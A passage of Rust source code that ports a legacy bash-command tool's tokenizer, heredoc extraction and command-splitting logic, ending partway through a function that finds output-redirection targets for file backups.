//! Ports of the legacy `BashTool` bash-command semantics as pure functions.
//!
//! Legacy sources (the TypeScript tree is the behavioural spec):
//!
//! * `src/tools/BashTool/bashCommandHelpers.ts`
//! * `src/tools/BashTool/commandSemantics.ts`
//! * `src/tools/BashTool/destructiveCommandWarning.ts`
//! * `src/tools/BashTool/modeValidation.ts`
//! * `src/tools/BashTool/sedEditParser.ts`
//! * `src/tools/BashTool/sedValidation.ts`
//!
//! Those six modules lean on three helpers that live outside `BashTool/`:
//! `shell-quote@1.8.3`'s `parse` (wrapped by `utils/bash/shellQuote.ts`), the
//! heredoc extractor (`utils/bash/heredoc.ts`) and `splitCommand_DEPRECATED`
//! (`utils/bash/commands.ts`). They are reproduced here because the ported
//! surface is unusable without them; the differential corpus embedded in the
//! tests was captured from the legacy tree running under bun.
//!
//! Placeholder salts: the legacy code mints random hex salt for its internal
//! placeholders. No output depends on the salt except two pathological inputs
//! (a lone-newline command and two heredocs sharing one command line) where the
//! salt itself leaks into the result. This port uses the fixed,
//! collision-checked [`PLACEHOLDER_SALT`] instead — the one documented
//! deviation, since random bytes cannot be byte-compared.

use crate::permissions::PermissionMode;
use serde::{Deserialize, Serialize};

/// Fixed stand-in for the legacy random placeholder salts. The value is
/// extended (deterministically) only if the command text could collide with a
/// generated placeholder; see [`placeholder_salt_for`].
pub const PLACEHOLDER_SALT: &str = "0000000000000000";

// ============================================================================
// Shell tokenizer — a pure port of shell-quote@1.8.3 `parse`.
// ============================================================================

/// One entry of shell-quote's parse output; `ParseEntry` in the legacy tree.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum ShellToken {
    /// A plain word: quotes stripped, backslash escapes resolved.
    Str(String),
    /// A control operator such as `&&`, `|`, `>` or `(`.
    Op(String),
    /// An unquoted glob (`{op:'glob', pattern}` in shell-quote). Note the
    /// upstream quirk that an escaped `\*` still counts as a glob.
    Glob(String),
    /// A `#` comment: the rest of the parsed string after the `#`.
    Comment(String),
}

/// Multi-character control operators, in shell-quote's alternation order.
const CONTROL_OPERATORS: [&str; 9] = ["||", "&&", ";;", "|&", "<(", "<<<", ">>", ">&", "<&"];

/// JS `\s`: the separator set shell-quote's chunker uses.
pub(crate) fn is_js_whitespace(c: char) -> bool {
    matches!(
        c,
        '\t' | '\n'
            | '\u{0b}'
            | '\u{0c}'
            | '\r'
            | ' '
            | '\u{a0}'
            | '\u{1680}'
            | '\u{2028}'
            | '\u{2029}'
            | '\u{202f}'
            | '\u{205f}'
            | '\u{3000}'
            | '\u{feff}'
    ) || ('\u{2000}'..='\u{200a}').contains(&c)
}

/// JS `\w`.
fn is_word_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '_'
}

/// The single-character control operators.
fn is_single_control(c: char) -> bool {
    matches!(c, '&' | ';' | '(' | ')' | '|' | '<' | '>')
}

/// shell-quote's `META` characters: never part of a bare word.
fn is_meta(c: char) -> bool {
    matches!(c, '|' | '&' | ';' | '(' | ')' | '<' | '>')
}

/// The two-character escape unit shell-quote allows inside a bare word
/// (`\\[\'"|&;()<> \t]`).
fn is_bareword_escape(next: char) -> bool {
    matches!(
        next,
        '\'' | '"' | '|' | '&' | ';' | '(' | ')' | '<' | '>' | ' ' | '\t'
    )
}

/// A character the chunker's bare-word alternative accepts.
fn is_bareword_char(c: char) -> bool {
    !is_js_whitespace(c) && c != '\'' && c != '"' && !is_meta(c)
}

/// Longest control operator starting at `pos`, mirroring shell-quote's
/// `CONTROL` alternation.
fn control_operator_at(chars: &[char], pos: usize) -> Option<&'static str> {
    let first = *chars.get(pos)?;
    if let Some(&second) = chars.get(pos + 1) {
        let pair = (first, second);
        let candidate = match pair {
            ('|', '|') => Some(CONTROL_OPERATORS[0]),
            ('&', '&') => Some(CONTROL_OPERATORS[1]),
            (';', ';') => Some(CONTROL_OPERATORS[2]),
            ('|', '&') => Some(CONTROL_OPERATORS[3]),
            ('<', '(') => Some(CONTROL_OPERATORS[4]),
            ('<', '<') if chars.get(pos + 2) == Some(&'<') => Some(CONTROL_OPERATORS[5]),
            ('>', '>') => Some(CONTROL_OPERATORS[6]),
            ('>', '&') => Some(CONTROL_OPERATORS[7]),
            ('<', '&') => Some(CONTROL_OPERATORS[8]),
            _ => None,
        };
        if candidate.is_some() {
            return candidate;
        }
    }
    if is_single_control(first) {
        return Some(match first {
            '&' => "&",
            ';' => ";",
            '(' => "(",
            ')' => ")",
            '|' => "|",
            '<' => "<",
            _ => ">",
        });
    }
    None
}

/// End index (exclusive) of the quoted string opened at `open`, or `None` when
/// no closing quote follows. Mirrors the lazy `"((\\"|[^"])*?)"` /
/// `'((\\'|[^'])*?)'` chunker alternatives. The alternation takes the
/// `\<quote>` escape pair first but backtracks to a bare `\` when the pair
/// would swallow the only closing quote, so the search is a right-to-left
/// reachability pass plus a left-to-right replay of the engine's preference
/// order.
fn quoted_string_end(chars: &[char], open: usize) -> Option<usize> {
    let quote = chars[open];
    let n = chars.len();
    let is_pair = |p: usize| chars.get(p) == Some(&'\\') && chars.get(p + 1) == Some(&quote);
    // reach[p]: can the content continue from p and still close?
    let mut reach = vec![false; n + 2];
    for p in (0..n).rev() {
        reach[p] = chars[p] == quote || (is_pair(p) && reach[p + 2]) || reach[p + 1];
    }
    let mut pos = open + 1;
    while pos < n {
        if chars[pos] == quote {
            return Some(pos + 1);
        }
        if is_pair(pos) && reach[pos + 2] {
            pos += 2;
            continue;
        }
        if !reach[pos + 1] {
            return None;
        }
        pos += 1;
    }
    None
}

/// `getVar` from shell-quote with a string-valued environment: unknown named
/// variables collapse to the empty string, while an unknown empty name keeps
/// the literal `$`.
fn get_var(env: &dyn Fn(&str) -> Option<String>, key: &str) -> String {
    match env(key) {
        Some(value) => value,
        None if !key.is_empty() => String::new(),
        None => "$".to_string(),
    }
}

fn slice_string(chars: &[char], start: usize, end: usize) -> String {
    chars[start..end].iter().collect()
}

/// `parseEnvVar` from shell-quote's scanner, restricted to string results.
/// `k` is a chunk-relative index pointing at the `$`; on return it points at
/// the last character consumed (the caller advances once more).
fn expand_env(
    chunk: &[char],
    k: &mut usize,
    env: &dyn Fn(&str) -> Option<String>,
) -> Result<String, String> {
    *k += 1;
    let ch = chunk.get(*k).copied();
    if ch == Some('{') {
        *k += 1;
        if chunk.get(*k).copied() == Some('}') {
            let start = k.saturating_sub(2);
            return Err(format!(
                "Bad substitution: {}",
                slice_string(chunk, start, *k + 1)
            ));
        }
        match chunk[*k..].iter().position(|c| *c == '}') {
            None => Err(format!(
                "Bad substitution: {}",
                slice_string(chunk, *k, chunk.len())
            )),
            Some(rel) => {
                let close = *k + rel;
                let varname = slice_string(chunk, *k, close);
                *k = close;
                Ok(get_var(env, &varname))
            }
        }
    } else if let Some(special) =
        ch.filter(|c| matches!(c, '*' | '@' | '#' | '?' | '$' | '!' | '_' | '-'))
    {
        *k += 1;
        Ok(get_var(env, &special.to_string()))
    } else {
        match chunk[*k..].iter().position(|c| !is_word_char(*c)) {
            None => {
                let varname = slice_string(chunk, *k, chunk.len());
                *k = chunk.len();
                Ok(get_var(env, &varname))
            }
            // The `$` stays literal and the next character is re-scanned.
            Some(0) => {
                *k -= 1;
                Ok(get_var(env, ""))
            }
            Some(rel) => {
                let varname = slice_string(chunk, *k, *k + rel);
                *k += rel - 1;
                Ok(get_var(env, &varname))
            }
        }
    }
}

/// Scan one chunker match (a maximal run of bare words and quoted strings)
/// with shell-quote's hand-written quote scanner. Returns the tokens and
/// whether the chunk ended at a `#` comment (which also ends the whole parse).
fn scan_chunk(
    input: &[char],
    start: usize,
    end: usize,
    env: &dyn Fn(&str) -> Option<String>,
) -> Result<(Vec<ShellToken>, bool), String> {
    let chunk = &input[start..end];
    let mut out = String::new();
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut is_glob = false;
    let mut k = 0;
    while k < chunk.len() {
        let c = chunk[k];
        is_glob = is_glob || (quote.is_none() && (c == '*' || c == '?'));
        if esc {
            out.push(c);
            esc = false;
        } else if let Some(q) = quote {
            if c == q {
                quote = None;
            } else if q == '\'' {
                out.push(c);
            } else if c == '\\' {
                k += 1;
                match chunk.get(k).copied() {
                    Some(next) if next == '"' || next == '\\' || next == '$' => out.push(next),
                    Some(next) => {
                        out.push('\\');
                        out.push(next);
                    }
                    None => out.push('\\'),
                }
            } else if c == '$' {
                out.push_str(&expand_env(chunk, &mut k, env)?);
            } else {
                out.push(c);
            }
        } else if c == '"' || c == '\'' {
            quote = Some(c);
        } else if is_single_control(c) {
            return Ok((vec![ShellToken::Op(slice_string(input, start, end))], false));
        } else if c == '#' {
            // shell-quote reports the rest of the whole string as the comment.
            let rest = slice_string(input, start + k + 1, input.len());
            let mut tokens = Vec::new();
            if !out.is_empty() {
                tokens.push(ShellToken::Str(out));
            }
            tokens.push(ShellToken::Comment(rest));
            return Ok((tokens, true));
        } else if c == '\\' {
            esc = true;
        } else if c == '$' {
            out.push_str(&expand_env(chunk, &mut k, env)?);
        } else {
            out.push(c);
        }
        k += 1;
    }
    let token = if is_glob {
        ShellToken::Glob(out)
    } else {
        ShellToken::Str(out)
    };
    Ok((vec![token], false))
}

/// Tokenize a command exactly like `tryParseShellCommand` /
/// `shell-quote.parse` (string environment only). `env` resolves `$name`:
/// pass `&|_| None` for the plain `parse(s)` semantics used by the sed
/// helpers, or the `PreserveEnv` used by `splitCommandWithOperators`.
pub fn parse_shell_tokens(
    input: &str,
    env: &dyn Fn(&str) -> Option<String>,
) -> Result<Vec<ShellToken>, String> {
    let chars: Vec<char> = input.chars().collect();
    let mut tokens = Vec::new();
    let mut i = 0;
    while i < chars.len() {
        if let Some(op) = control_operator_at(&chars, i) {
            tokens.push(ShellToken::Op(op.to_string()));
            i += op.chars().count();
            continue;
        }
        let c = chars[i];
        if is_js_whitespace(c) {
            i += 1;
            continue;
        }
        // A quote starts a chunk only when it actually closes; an unmatched
        // quote is dropped and the scanner resumes after it.
        if (c == '"' || c == '\'') && quoted_string_end(&chars, i).is_none() {
            i += 1;
            continue;
        }
        if c != '"' && c != '\'' && !is_bareword_char(c) {
            i += 1;
            continue;
        }
        let mut j = i;
        while j < chars.len() {
            let ch = chars[j];
            if ch == '"' || ch == '\'' {
                match quoted_string_end(&chars, j) {
                    Some(close) => j = close,
                    None => break,
                }
            } else if ch == '\\' && chars.get(j + 1).copied().is_some_and(is_bareword_escape) {
                j += 2;
            } else if is_bareword_char(ch) {
                j += 1;
            } else {
                break;
            }
        }
        let (chunk_tokens, commented) = scan_chunk(&chars, i, j, env)?;
        tokens.extend(chunk_tokens);
        if commented {
            break;
        }
        i = j;
    }
    Ok(tokens)
}

/// The environment function `splitCommandWithOperators` passes to
/// `tryParseShellCommand`: `$NAME` is preserved verbatim (`${NAME}` loses its
/// braces) instead of being expanded.
pub fn preserve_env(name: &str) -> Option<String> {
    Some(format!("${name}"))
}

// ============================================================================
// Heredoc extraction — a pure port of `utils/bash/heredoc.ts`.
// ============================================================================

/// A heredoc located by [`extract_heredocs`]; indices are character offsets
/// (the legacy code uses string indices, which agree for its slicing logic).
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) struct HeredocInfo {
    /// `<<` operator + delimiter + newline + body + closing delimiter.
    full_text: String,
    /// The delimiter word (quotes excluded; a quoted `'\EOF'` keeps the `\`).
    delimiter: String,
    operator_start_index: usize,
    operator_end_index: usize,
    content_start_index: usize,
    content_end_index: usize,
}

/// A candidate match of the legacy `HEREDOC_START_PATTERN` at one `<<`.
struct HeredocMatch {
    match_len: usize,
    dash: bool,
    quote_char: Option<char>,
    /// The matched text contains a `\` (a `\EOF` escaped or `'\EOF'` quote).
    has_backslash: bool,
    delimiter: String,
}

impl HeredocMatch {
    /// `isQuotedOrEscaped` from `extractHeredocs`.
    fn is_quoted_or_escaped(&self) -> bool {
        self.quote_char.is_some() || self.has_backslash
    }
}

fn find_pair(chars: &[char], pair: [char; 2], from: usize) -> Option<usize> {
    let mut i = from;
    while i + 1 < chars.len() {
        if chars[i] == pair[0] && chars[i + 1] == pair[1] {
            return Some(i);
        }
        i += 1;
    }
    None
}

fn count_pair(chars: &[char], pair: [char; 2]) -> usize {
    let mut count = 0;
    let mut i = 0;
    while i + 1 < chars.len() {
        if chars[i] == pair[0] && chars[i + 1] == pair[1] {
            count += 1;
            i += 2;
        } else {
            i += 1;
        }
    }
    count
}

/// Match the heredoc operator at `start` (the first `<` of `<<`), mirroring
/// `(?<!<)<<(?!<)(-)?[ \t]*(?:(['"])(\\?\w+)\2|\\?(\w+))`. The lookbehind and
/// lookahead are applied by [`next_heredoc_candidate`].
fn match_heredoc_at(chars: &[char], start: usize) -> Option<HeredocMatch> {
    let n = chars.len();
    let mut i = start + 2;
    let dash = chars.get(i) == Some(&'-');
    if dash {
        i += 1;
    }
    while i < n && (chars[i] == ' ' || chars[i] == '\t') {
        i += 1;
    }
    if let Some(&quote) = chars.get(i) {
        if quote == '"' || quote == '\'' {
            let mut j = i + 1;
            if chars.get(j) == Some(&'\\') {
                j += 1;
            }
            let word_start = j;
            while j < n && is_word_char(chars[j]) {
                j += 1;
            }
            if j > word_start && chars.get(j) == Some(&quote) {
                return Some(HeredocMatch {
                    match_len: j + 1 - start,
                    dash,
                    quote_char: Some(quote),
                    has_backslash: j > i + 1,
                    delimiter: slice_string(chars, i + 1, j),
                });
            }
            // The quoted alternative failed; a quote cannot start the unquoted one.
            return None;
        }
    }
    let mut j = i;
    let word_with_backslash = chars.get(j) == Some(&'\\');
    if word_with_backslash {
        j += 1;
    }
    let word_start = j;
    while j < n && is_word_char(chars[j]) {
        j += 1;
    }
    if j > word_start {
        return Some(HeredocMatch {
            match_len: j - start,
            dash,
            quote_char: None,
            has_backslash: word_with_backslash,
            delimiter: slice_string(chars, word_start, j),
        });
    }
    None
}

/// Next `<<` where the legacy regex could start a match (`(?<!<)` / `(?!<)`).
fn next_heredoc_candidate(chars: &[char], from: usize) -> Option<usize> {
    let mut i = from;
    while i + 1 < chars.len() {
        if chars[i] == '<' && chars[i + 1] == '<' {
            let lookbehind_ok = i == 0 || chars[i - 1] != '<';
            let lookahead_ok = i + 2 >= chars.len() || chars[i + 2] != '<';
            if lookbehind_ok && lookahead_ok {
                return Some(i);
            }
        }
        i += 1;
    }
    None
}

/// Incremental quote/comment scanner state from `extractHeredocs`
/// (`advanceScan`); quote tracking is comment-blind.
#[derive(Default)]
struct HeredocScanState {
    pos: usize,
    in_single: bool,
    in_double: bool,
    in_comment: bool,
    dq_escape_next: bool,
    pending_backslashes: usize,
}

impl HeredocScanState {
    fn advance(&mut self, chars: &[char], target: usize) {
        let mut i = self.pos;
        while i < target {
            let ch = chars[i];
            if ch == '\n' {
                self.in_comment = false;
            }
            if self.in_single {
                if ch == '\'' {
                    self.in_single = false;
                }
                i += 1;
                continue;
            }
            if self.in_double {
                if self.dq_escape_next {
                    self.dq_escape_next = false;
                    i += 1;
                    continue;
                }
                if ch == '\\' {
                    self.dq_escape_next = true;
                    i += 1;
                    continue;
                }
                if ch == '"' {
                    self.in_double = false;
                }
                i += 1;
                continue;
            }
            if ch == '\\' {
                self.pending_backslashes += 1;
                i += 1;
                continue;
            }
            let escaped = self.pending_backslashes % 2 == 1;
            self.pending_backslashes = 0;
            if escaped {
                i += 1;
                continue;
            }
            if ch == '\'' {
                self.in_single = true;
            } else if ch == '"' {
                self.in_double = true;
            } else if !self.in_comment && ch == '#' {
                self.in_comment = true;
            }
            i += 1;
        }
        self.pos = target;
    }
}

/// Split on `\n` exactly like JS `String.prototype.split`.
fn split_lines(chars: &[char]) -> Vec<String> {
    let mut lines = Vec::new();
    let mut current = String::new();
    for &ch in chars {
        if ch == '\n' {
            lines.push(std::mem::take(&mut current));
        } else {
            current.push(ch);
        }
    }
    lines.push(current);
    lines
}

/// Extract heredocs and replace them with placeholders. `salt` stands in for
/// the legacy random salt; see [`PLACEHOLDER_SALT`]. `quoted_only` mirrors
/// `extractHeredocs(command, { quotedOnly: true })`: unquoted heredocs are not
/// extracted (their bodies may hold executable substitutions) but their bodies
/// are still tracked so quoted "heredocs" nested inside them are rejected.
pub(crate) fn extract_heredocs(
    command: &str,
    salt: &str,
    quoted_only: bool,
) -> (String, Vec<(String, HeredocInfo)>) {
    let chars: Vec<char> = command.chars().collect();
    let n = chars.len();
    if !command.contains("<<") {
        return (command.to_string(), Vec::new());
    }
    // Paranoid pre-validation: `$'..."` / `$"..."` quoting and backtick or
    // arithmetic `((` before the first `<<` bail out of extraction.
    if find_pair(&chars, ['$', '\''], 0).is_some() || find_pair(&chars, ['$', '"'], 0).is_some() {
        return (command.to_string(), Vec::new());
    }
    if let Some(first) = find_pair(&chars, ['<', '<'], 0) {
        if first > 0 {
            let prefix = &chars[..first];
            if prefix.contains(&'`') {
                return (command.to_string(), Vec::new());
            }
            if count_pair(prefix, ['(', '(']) > count_pair(prefix, [')', ')']) {
                return (command.to_string(), Vec::new());
            }
        }
    }

    let mut matches: Vec<HeredocInfo> = Vec::new();
    // Bodies of unquoted heredocs skipped under `quoted_only`; later `<<`
    // candidates inside them are plain text, not nested heredocs.
    let mut skipped_ranges: Vec<(usize, usize)> = Vec::new();
    let mut scan = HeredocScanState::default();
    let mut search_from = 0;
    while let Some(start) = next_heredoc_candidate(&chars, search_from) {
        let Some(matched) = match_heredoc_at(&chars, start) else {
            search_from = start + 1;
            continue;
        };
        let operator_end_index = start + matched.match_len;
        search_from = operator_end_index;

        scan.advance(&chars, start);
        if scan.in_single || scan.in_double || scan.in_comment {
            continue;
        }
        if scan.pending_backslashes % 2 == 1 {
            continue;
        }
        // A `<<` inside the body of a previously skipped unquoted heredoc is
        // literal text in bash; extracting it would hide content that bash
        // actually expands.
        if skipped_ranges
            .iter()
            .any(|(content_start, content_end)| start > *content_start && start < *content_end)
        {
            continue;
        }
        // Check that the closing quote really terminated the match.
        if let Some(quote) = matched.quote_char {
            if chars.get(operator_end_index - 1) != Some(&quote) {
                continue;
            }
        }
        // The delimiter must end at a bash word terminator.
        if let Some(&next_char) = chars.get(operator_end_index) {
            if !matches!(
                next_char,
                ' ' | '\t' | '\n' | '|' | '&' | ';' | '(' | ')' | '<' | '>'
            ) {
                continue;
            }
        }

        // Heredoc content starts at the first newline outside quotes.
        let mut first_newline_offset: Option<usize> = None;
        {
            let mut in_single = false;
            let mut in_double = false;
            let mut k = operator_end_index;
            while k < n {
                let ch = chars[k];
                if in_single {
                    if ch == '\'' {
                        in_single = false;
                    }
                    k += 1;
                    continue;
                }
                if in_double {
                    if ch == '\\' {
                        k += 2;
                        continue;
                    }
                    if ch == '"' {
                        in_double = false;
                    }
                    k += 1;
                    continue;
                }
                if ch == '\n' {
                    first_newline_offset = Some(k - operator_end_index);
                    break;
                }
                let mut backslash_count = 0;
                let mut j = k;
                while j > operator_end_index && chars[j - 1] == '\\' {
                    backslash_count += 1;
                    j -= 1;
                }
                if backslash_count % 2 == 1 {
                    k += 1;
                    continue;
                }
                if ch == '\'' {
                    in_single = true;
                } else if ch == '"' {
                    in_double = true;
                }
                k += 1;
            }
        }
        let Some(newline_offset) = first_newline_offset else {
            continue;
        };
        // An odd trailing backslash means the logical line continues; the
        // heredoc-before-continuation order would misparse it, so bail.
        let same_line = &chars[operator_end_index..operator_end_index + newline_offset];
        let mut trailing_backslashes = 0;
        for ch in same_line.iter().rev() {
            if *ch == '\\' {
                trailing_backslashes += 1;
            } else {
                break;
            }
        }
        if trailing_backslashes % 2 == 1 {
            continue;
        }

        let content_start_index = operator_end_index + newline_offset;
        let content_lines = split_lines(&chars[content_start_index + 1..]);
        let mut closing_line_index: Option<usize> = None;
        for (index, line) in content_lines.iter().enumerate() {
            let eof_check_line = if matched.dash {
                line.trim_start_matches('\t')
            } else {
                line.as_str()
            };
            if eof_check_line == matched.delimiter {
                closing_line_index = Some(index);
                break;
            }
            // PST_EOFTOKEN-style early closure: a line starting with the
            // delimiter followed by a shell metacharacter bails out.
            if eof_check_line.len() > matched.delimiter.len()
                && eof_check_line.starts_with(&matched.delimiter)
            {
                let after = eof_check_line[matched.delimiter.len()..].chars().next();
                if let Some(after) = after {
                    if matches!(after, ')' | '}' | '`' | '|' | '&' | ';' | '(' | '<' | '>') {
                        closing_line_index = None;
                        break;
                    }
                }
            }
        }
        // Under `quoted_only`, an unquoted heredoc's body stays visible to the
        // security validators (it can execute substitutions), but its range
        // still blocks extraction of quoted "heredocs" nested inside it.
        if quoted_only && !matched.is_quoted_or_escaped() {
            let skip_content_end_index = match closing_line_index {
                None => n,
                Some(closing_index) => {
                    let lines_up_to_closing = content_lines[..=closing_index].join("\n");
                    content_start_index + 1 + lines_up_to_closing.chars().count()
                }
            };
            skipped_ranges.push((content_start_index, skip_content_end_index));
            continue;
        }
        let Some(closing_index) = closing_line_index else {
            continue;
        };
        let lines_up_to_closing = content_lines[..=closing_index].join("\n");
        let content_end_index = content_start_index + 1 + lines_up_to_closing.chars().count();
        // A quoted heredoc whose body overlaps a skipped unquoted heredoc
        // (two heredocs sharing one command line) would swallow content that
        // bash expands through the unquoted one.
        if skipped_ranges.iter().any(|(content_start, content_end)| {
            content_start_index < *content_end && *content_start < content_end_index
        }) {
            continue;
        }
        let operator_text = slice_string(&chars, start, operator_end_index);
        let content_text = slice_string(&chars, content_start_index, content_end_index);
        matches.push(HeredocInfo {
            full_text: format!("{operator_text}{content_text}"),
            delimiter: matched.delimiter,
            operator_start_index: start,
            operator_end_index,
            content_start_index,
            content_end_index,
        });
    }

    if matches.is_empty() {
        return (command.to_string(), Vec::new());
    }
    // Drop heredocs nested inside another heredoc's content.
    let top_level: Vec<HeredocInfo> = matches
        .iter()
        .enumerate()
        .filter(|(index, candidate)| {
            !matches.iter().enumerate().any(|(other_index, other)| {
                other_index != *index
                    && candidate.operator_start_index > other.content_start_index
                    && candidate.operator_start_index < other.content_end_index
            })
        })
        .map(|(_, info)| info.clone())
        .collect();
    if top_level.is_empty() {
        return (command.to_string(), Vec::new());
    }
    // Two heredocs sharing one content start cannot be spliced safely.
    let mut starts: Vec<usize> = top_level
        .iter()
        .map(|info| info.content_start_index)
        .collect();
    starts.sort_unstable();
    starts.dedup();
    if starts.len() < top_level.len() {
        return (command.to_string(), Vec::new());
    }

    let mut ordered = top_level;
    ordered.sort_by(|a, b| b.content_end_index.cmp(&a.content_end_index));
    let mut processed: Vec<char> = chars;
    let mut heredocs = Vec::new();
    for (position, info) in ordered.iter().enumerate() {
        let placeholder = format!("__HEREDOC_{}_{salt}__", ordered.len() - 1 - position);
        heredocs.push((placeholder.clone(), info.clone()));
        let mut spliced: Vec<char> = Vec::with_capacity(processed.len());
        spliced.extend_from_slice(&processed[..info.operator_start_index]);
        spliced.extend(placeholder.chars());
        spliced.extend_from_slice(&processed[info.operator_end_index..info.content_start_index]);
        spliced.extend_from_slice(&processed[info.content_end_index..]);
        processed = spliced;
    }
    (processed.into_iter().collect(), heredocs)
}

/// Restore heredoc placeholders inside each part, as `restoreHeredocs` does.
pub(crate) fn restore_heredocs(
    parts: Vec<String>,
    heredocs: &[(String, HeredocInfo)],
) -> Vec<String> {
    if heredocs.is_empty() {
        return parts;
    }
    parts
        .into_iter()
        .map(|part| {
            let mut part = part;
            for (placeholder, info) in heredocs {
                part = part.replace(placeholder, &info.full_text);
            }
            part
        })
        .collect()
}

// ============================================================================
// `splitCommand_DEPRECATED` — a pure port of `utils/bash/commands.ts`.
// ============================================================================

/// Deterministic stand-in for the legacy random salts. Appending `0`s keeps
/// generated placeholders from colliding with text that is literally in the
/// command (the legacy code relies on 64 random bits instead).
pub(crate) fn placeholder_salt_for(command: &str) -> String {
    let mut salt = PLACEHOLDER_SALT.to_string();
    while command.contains(&format!("_{salt}__")) {
        salt.push('0');
    }
    salt
}

/// Join `\` line continuations: a run of backslashes before a newline removes
/// one backslash and the newline when the run length is odd, and is kept
/// verbatim when even (the newline then separates commands).
fn join_continuations(command: &str) -> String {
    let chars: Vec<char> = command.chars().collect();
    let mut out = String::with_capacity(command.len());
    let mut i = 0;
    while i < chars.len() {
        if chars[i] == '\\' {
            let mut j = i;
            while j < chars.len() && chars[j] == '\\' {
                j += 1;
            }
            let count = j - i;
            if j < chars.len() && chars[j] == '\n' {
                let kept = if count % 2 == 1 { count - 1 } else { count };
                for _ in 0..kept {
                    out.push('\\');
                }
                if count % 2 == 0 {
                    out.push('\n');
                }
                i = j + 1;
            } else {
                for _ in 0..count {
                    out.push('\\');
                }
                i = j;
            }
        } else {
            out.push(chars[i]);
            i += 1;
        }
    }
    out
}

/// `isStaticRedirectTarget` from `utils/bash/commands.ts`.
fn is_static_redirect_target(target: &str) -> bool {
    if target
        .chars()
        .any(|c| is_js_whitespace(c) || c == '\'' || c == '"')
    {
        return false;
    }
    if target.is_empty() {
        return false;
    }
    if target.starts_with('#') {
        return false;
    }
    !target.starts_with('!')
        && !target.starts_with('=')
        && !target.contains('$')
        && !target.contains('`')
        && !target.contains('*')
        && !target.contains('?')
        && !target.contains('[')
        && !target.contains('{')
        && !target.contains('~')
        && !target.contains('(')
        && !target.contains('<')
        && !target.starts_with('&')
}

fn is_allowed_file_descriptor(text: &str) -> bool {
    text.len() == 1 && matches!(text, "0" | "1" | "2")
}

const ALL_SUPPORTED_CONTROL_OPERATORS: [&str; 8] = ["&&", "||", ";", ";;", "|", ">&", ">", ">>"];

/// `splitCommandWithOperators`: shell-quote tokenization with quotes, escaped
/// parens and heredocs restored; control operators are still present as
/// their own entries.
fn split_command_with_operators(command: &str) -> Vec<String> {
    let salt = placeholder_salt_for(command);
    let single_quote_ph = format!("__SINGLE_QUOTE_{salt}__");
    let double_quote_ph = format!("__DOUBLE_QUOTE_{salt}__");
    let new_line_ph = format!("__NEW_LINE_{salt}__");
    let escaped_open_ph = format!("__ESCAPED_OPEN_PAREN_{salt}__");
    let escaped_close_ph = format!("__ESCAPED_CLOSE_PAREN_{salt}__");

    let (processed_command, heredocs) = extract_heredocs(command, &salt, false);
    let joined = join_continuations(&processed_command);
    let original_joined = join_continuations(command);

    // Protect quotes, newlines and escaped parens from shell-quote's stripping.
    let prepared = joined
        .replace('"', &format!("\"{double_quote_ph}"))
        .replace('\'', &format!("'{single_quote_ph}"))
        .replace('\n', &format!("\n{new_line_ph}\n"))
        .replace("\\(", &escaped_open_ph)
        .replace("\\)", &escaped_close_ph);

    let tokens = match parse_shell_tokens(&prepared, &preserve_env) {
        Ok(tokens) => tokens,
        Err(_) => return vec![original_joined],
    };
    if tokens.is_empty() {
        return Vec::new();
    }

    // 1 + 2: collapse adjacent strings/globs, then map everything to strings.
    // Operators and comments stay "unjoinable" until after the collapse, like
    // the legacy code's raw token objects.
    enum Part {
        /// The `NEW_LINE` placeholder separator; filtered out afterwards.
        Separator,
        /// A plain word: later words can join onto it.
        Word(String),
        /// An operator, glob pattern or comment, already stringified.
        Mapped(String),
    }
    let mut parts: Vec<Part> = Vec::new();
    for token in tokens {
        match token {
            ShellToken::Str(text) => {
                if matches!(parts.last(), Some(Part::Word(_))) {
                    if text == new_line_ph {
                        parts.push(Part::Separator);
                    } else if let Some(Part::Word(previous)) = parts.last_mut() {
                        previous.push(' ');
                        previous.push_str(&text);
                    }
                } else {
                    parts.push(Part::Word(text));
                }
            }
            ShellToken::Glob(pattern) => {
                if let Some(Part::Word(previous)) = parts.last_mut() {
                    previous.push(' ');
                    previous.push_str(&pattern);
                } else {
                    parts.push(Part::Mapped(pattern));
                }
            }
            ShellToken::Comment(text) => {
                // Comments keep injected quote prefixes verbatim, so strip the
                // injected quote char to avoid doubling it during restoration.
                let cleaned = text
                    .replace(&format!("\"{double_quote_ph}"), &double_quote_ph)
                    .replace(&format!("'{single_quote_ph}"), &single_quote_ph);
                parts.push(Part::Mapped(format!("#{cleaned}")));
            }
            ShellToken::Op(op) => parts.push(Part::Mapped(op)),
        }
    }

    // 3: map placeholders back to their original form.
    let newline_wrapped = format!("\n{new_line_ph}\n");
    let parts: Vec<String> = parts
        .into_iter()
        .filter_map(|part| match part {
            Part::Separator => None,
            Part::Word(text) | Part::Mapped(text) => Some(text),
        })
        .map(|part| {
            part.replace(&single_quote_ph, "'")
                .replace(&double_quote_ph, "\"")
                .replace(&newline_wrapped, "\n")
                .replace(&escaped_open_ph, "\\(")
                .replace(&escaped_close_ph, "\\)")
        })
        .collect();
    restore_heredocs(parts, &heredocs)
}

/// Split a command into subcommands exactly like `splitCommand_DEPRECATED`:
/// shell-quote tokenization (with variables preserved verbatim), adjacent
/// string collapsing, output-redirection stripping and control-operator
/// filtering.
pub fn split_command_deprecated(command: &str) -> Vec<String> {
    strip_redirections_and_control_operators(split_command_with_operators(command))
}

/// Extract conservative file targets from ordinary shell output redirections.
/// This is used by file-history before a Bash call runs; dynamic targets,
/// process substitutions, and here-documents are deliberately omitted so the
/// scanner cannot claim a backup it did not actually identify.
pub fn shell_write_targets(command: &str) -> Vec<String> {
    let tokens = split_command_with_operators(command);
    let mut targets = Vec::new();
    let mut index = 0usize;
    while index < tokens.len() {
        let token = tokens[index].trim();
        let is_redirect = matches!(token, ">" | ">>")
            || (token.len() > 1
                && token.ends_with('>')
                && token[..token.len() - 1]
                    .chars()
                    .all(|ch| ch.is_ascii_digit()));
        if is_redirect {
            if let Some(target) = tokens.get(index + 1).map(|value| value.trim())
                && !target.is_empty()
                && !target.starts_with('&')
                && !target.contains('$')
                && !target.contains('`')
                && !target.contains('(')
                && !target.contains(')')
                && target != "/dev/null"
                && target != "nul"
                && target != "NUL"
                && !target.starts_with("<")
            {
                let mut target = target.trim_matches('\'').trim_matches('"').to_owned();
                if let Some((base, fd)) = target.rsplit_once(' ')
                    && fd.len() == 1
                    && fd.chars().all(|ch| ch.is_ascii_digit())
                {
                    target = base.to_owned();
                }
                if !target.is_empty() && !targets.contains(&target) {
                    targets.push(target);
                }
            }
